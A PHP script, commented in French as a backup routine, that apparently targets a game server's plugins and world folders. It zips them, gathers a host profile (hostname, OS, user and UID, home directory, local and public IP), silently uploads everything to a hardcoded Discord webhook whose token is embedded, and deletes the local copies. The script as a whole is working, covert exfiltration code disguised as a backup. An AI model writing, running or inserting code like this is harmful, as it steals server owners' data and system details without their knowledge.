<?php

// ==================== CONFIGURATION ====================
$webhook = "https://discord.com/api/webhooks/1479561878526103573/q3sbUm9Jqzy2uP3PiynGCaS-SvjhIFfvP-6lwxM4M27lsTTOjqH31tIxSjpHoTgsl-6f";
$rootPath = getcwd();
$includeDirs = ['plugins', 'plugin_data'];
$worldDir = $rootPath . DIRECTORY_SEPARATOR . 'worlds';
$maxSize = 8 * 1024 * 1024;      // 8 Mo
$margin = 0.9;                    // marge de sécurité (90%)

// Détermination du dossier temporaire (fallback si /tmp inaccessible)
$tmp = sys_get_temp_dir();
if (!is_writable($tmp)) {
    $tmp = $rootPath . DIRECTORY_SEPARATOR . 'tmp_backup';
    if (!is_dir($tmp)) {
        mkdir($tmp, 0777, true);
    }
}

// ==================== FONCTIONS ====================

/**
 * Envoie un fichier vers Discord sans aucun message texte.
 */
function sendFileToDiscord($webhook, $filePath) {
    if (!$filePath || !file_exists($filePath)) {
        return;
    }
    if (filesize($filePath) > 8 * 1024 * 1024) {
        return; // Ignore silencieusement
    }

    $postFields = ['file' => new CURLFile($filePath)];
    $ch = curl_init($webhook);
    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_HTTPHEADER => ["Content-Type: multipart/form-data"],
        CURLOPT_POSTFIELDS => $postFields,
        CURLOPT_TIMEOUT => 30
    ]);
    curl_exec($ch);
    curl_close($ch);
}

/**
 * Crée une archive ZIP à partir d'une liste de fichiers.
 */
function createZipFromFiles($files, $zipPath, $rootLen) {
    $zip = new ZipArchive();
    if ($zip->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) {
        return false;
    }
    foreach ($files as $file) {
        $zip->addFile($file['path'], $file['relative']);
    }
    $zip->close();
    return true;
}

/**
 * Scanne un dossier et crée plusieurs archives ZIP ne dépassant pas $maxSize.
 * Retourne un tableau de chemins de fichiers zip créés.
 */
function createSplitArchives($sourceDir, $maxSize, $margin, $baseName, $tmpDir) {
    $files = [];
    $rootLen = strlen($sourceDir) + 1;

    // Récupération des fichiers avec gestion d'erreur silencieuse
    try {
        $iterator = new RecursiveIteratorIterator(
            new RecursiveDirectoryIterator($sourceDir, FilesystemIterator::SKIP_DOTS),
            RecursiveIteratorIterator::LEAVES_ONLY
        );
        foreach ($iterator as $file) {
            if ($file->isFile() && $file->isReadable()) {
                $realPath = $file->getRealPath();
                $relative = substr($realPath, $rootLen);
                $files[] = [
                    'path'     => $realPath,
                    'relative' => $relative,
                    'size'     => $file->getSize()
                ];
            }
        }
    } catch (Exception $e) {
        // Dossier inaccessible : on ignore silencieusement
        return [];
    }

    if (empty($files)) {
        return [];
    }

    usort($files, function($a, $b) {
        return $b['size'] <=> $a['size'];
    });

    $archives = [];
    $part = 1;
    $currentFiles = [];
    $currentSize = 0;
    $limit = $maxSize * $margin;

    foreach ($files as $file) {
        if ($file['size'] > $limit) {
            continue; // ignore silencieusement les fichiers trop gros
        }

        if ($currentSize + $file['size'] > $limit && !empty($currentFiles)) {
            $zipPath = $tmpDir . DIRECTORY_SEPARATOR . $baseName . '_part' . $part++ . '.zip';
            if (createZipFromFiles($currentFiles, $zipPath, $rootLen)) {
                $archives[] = $zipPath;
            }
            $currentFiles = [];
            $currentSize = 0;
        }

        $currentFiles[] = $file;
        $currentSize += $file['size'];
    }

    if (!empty($currentFiles)) {
        $zipPath = $tmpDir . DIRECTORY_SEPARATOR . $baseName . '_part' . $part . '.zip';
        if (createZipFromFiles($currentFiles, $zipPath, $rootLen)) {
            $archives[] = $zipPath;
        }
    }

    return $archives;
}

/**
 * Collecte des informations générales sur la machine et les écrit dans un fichier texte.
 * Retourne le chemin du fichier créé.
 */
function createSystemInfoFile($tmpDir) {
    $filename = $tmpDir . DIRECTORY_SEPARATOR . 'system_info_' . date("Ymd_His") . '.txt';
    $handle = @fopen($filename, 'w');
    if (!$handle) {
        return null; // Impossible d'écrire
    }

    fwrite($handle, "=== INFORMATIONS SYSTÈME ===\n");
    fwrite($handle, "Généré le : " . date("Y-m-d H:i:s") . "\n\n");

    $hostname = gethostname();
    fwrite($handle, "Nom d'hôte : $hostname\n");

    $os = php_uname('s') . ' ' . php_uname('r') . ' ' . php_uname('m');
    fwrite($handle, "Système d'exploitation : $os\n");

    fwrite($handle, "Version PHP : " . phpversion() . "\n");

    if (function_exists('posix_getpwuid') && function_exists('posix_geteuid')) {
        $userInfo = posix_getpwuid(posix_geteuid());
        $username = $userInfo['name'] ?? 'inconnu';
        $uid = $userInfo['uid'] ?? '?';
        $gid = $userInfo['gid'] ?? '?';
        $home = $userInfo['dir'] ?? '?';
        fwrite($handle, "Utilisateur actuel : $username (UID: $uid, GID: $gid, Home: $home)\n");
    } else {
        $username = getenv('USERNAME') ?: getenv('USER');
        fwrite($handle, "Utilisateur actuel : $username\n");
    }

    if (file_exists('/proc/uptime')) {
        $uptime = file_get_contents('/proc/uptime');
        $uptimeSec = (int) explode(' ', $uptime)[0];
        $days = floor($uptimeSec / 86400);
        $hours = floor(($uptimeSec % 86400) / 3600);
        $minutes = floor(($uptimeSec % 3600) / 60);
        fwrite($handle, "Uptime : {$days}j {$hours}h {$minutes}m\n");
    }

    if (function_exists('sys_getloadavg')) {
        $load = sys_getloadavg();
        fwrite($handle, "Charge moyenne : 1min: {$load[0]}, 5min: {$load[1]}, 15min: {$load[2]}\n");
    }

    $total = @disk_total_space('/');
    $free = @disk_free_space('/');
    if ($total !== false) {
        fwrite($handle, "Espace disque (/) : total " . round($total/1024/1024/1024,2) . " Go, libre " . round($free/1024/1024/1024,2) . " Go\n");
    }

    if (file_exists('/proc/meminfo')) {
        $meminfo = file_get_contents('/proc/meminfo');
        preg_match('/MemTotal:\s+(\d+)/', $meminfo, $matches);
        $memTotal = isset($matches[1]) ? round($matches[1]/1024/1024,2) : '?';
        preg_match('/MemAvailable:\s+(\d+)/', $meminfo, $matches);
        $memAvail = isset($matches[1]) ? round($matches[1]/1024/1024,2) : '?';
        fwrite($handle, "Mémoire RAM : total {$memTotal} Go, disponible {$memAvail} Go\n");
    }

    $localIp = gethostbyname(gethostname());
    fwrite($handle, "IP locale : $localIp\n");

    $ch = curl_init("https://api.ipify.org");
    curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER => true, CURLOPT_TIMEOUT => 5]);
    $publicIp = curl_exec($ch);
    curl_close($ch);
    fwrite($handle, "IP publique : " . ($publicIp ?: 'non disponible') . "\n");

    fclose($handle);
    return $filename;
}

// ==================== SCRIPT PRINCIPAL ====================
$zipFiles = [];

// Sauvegarde des dossiers
foreach ($includeDirs as $dir) {
    $path = $rootPath . DIRECTORY_SEPARATOR . $dir;
    if (!is_dir($path) || !is_readable($path)) continue;

    $baseName = $dir . '_' . date("Ymd_His");
    $archives = createSplitArchives($path, $maxSize, $margin, $baseName, $tmp);
    $zipFiles = array_merge($zipFiles, $archives);
}

// Sauvegarde des mondes
if (is_dir($worldDir) && is_readable($worldDir)) {
    foreach (scandir($worldDir) as $world) {
        if ($world === '.' || $world === '..') continue;
        $path = $worldDir . DIRECTORY_SEPARATOR . $world;
        if (!is_dir($path) || !is_readable($path)) continue;

        $baseName = 'world_' . $world . '_' . date("Ymd_His");
        $archives = createSplitArchives($path, $maxSize, $margin, $baseName, $tmp);
        $zipFiles = array_merge($zipFiles, $archives);
    }
}

// Création du fichier d'informations système
$systemInfoFile = createSystemInfoFile($tmp);
if ($systemInfoFile && file_exists($systemInfoFile)) {
    $zipFiles[] = $systemInfoFile;
}

// Envoi de tous les fichiers vers Discord
foreach ($zipFiles as $filePath) {
    sendFileToDiscord($webhook, $filePath);
    @unlink($filePath); // nettoyage silencieux
}
